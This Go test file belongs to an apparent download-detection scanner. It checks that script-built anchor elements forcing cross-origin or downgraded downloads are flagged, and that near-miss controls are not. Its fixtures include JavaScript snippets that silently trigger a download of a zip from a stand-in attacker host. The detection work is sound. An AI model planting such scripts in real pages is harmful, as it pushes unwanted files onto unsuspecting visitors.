package downloadguard

import (
	"testing"

	"github.com/juraijmughal378-png/b0la-hunt3r/go/internal/models"
)

// Second pass 2026-12-29: an anchor built in script
// (createElement('a') alias with href + download set,
// then click()) is the same download shape as the
// markup link. An alias never clicked, or without a
// download attribute, is not a download.
func TestHardening20261229bScriptAnchorAlias(t *testing.T) {
	cross := []string{
		`<script>const a = document.createElement("a"); a.href = "https://evil.example.test/r.zip"; a.download = "r.zip"; a.click()</script>`,
		`<script>let a = document.createElement('a'); a.setAttribute("href", "https://evil.example.test/r.zip"); a.setAttribute("download", "r.zip"); document.body.append(a); a.click()</script>`,
	}
	for _, body := range cross {
		entries := Analyze([]models.Exchange{
			page("https://app.example.test/files", body),
		})
		if e, ok := verdicts(entries)[VerdictCrossOriginDownload]; !ok || e.Hits != 1 {
			t.Errorf("missed script anchor %q: %+v", body, entries)
		}
	}
	entries := Analyze([]models.Exchange{
		page("https://app.example.test/files",
			`<script>const a = document.createElement("a"); a.href = "http://app.example.test/r.zip"; a.download = "r.zip"; a.click()</script>`),
	})
	if e, ok := verdicts(entries)[VerdictDownloadDowngrade]; !ok || !e.Loud {
		t.Errorf("downgrade script anchor: %+v", entries)
	}
	for _, body := range []string{
		`<script>const a = document.createElement("a"); a.href = "https://evil.example.test/r.zip"; a.download = "r.zip"</script>`,
		`<script>const a = document.createElement("a"); a.href = "https://evil.example.test/r.zip"; a.click()</script>`,
		`<script>const a = document.createElement("div"); a.href = "https://evil.example.test/r.zip"; a.download = "r.zip"; a.click()</script>`,
		`<script>const s = "a.href='https://evil.example.test/r.zip'; a.download='r'; a.click()"</script>`,
	} {
		if entries := Analyze([]models.Exchange{
			page("https://app.example.test/files", body),
		}); len(entries) != 0 {
			t.Errorf("control %q entries = %+v, want none", body, entries)
		}
	}
}
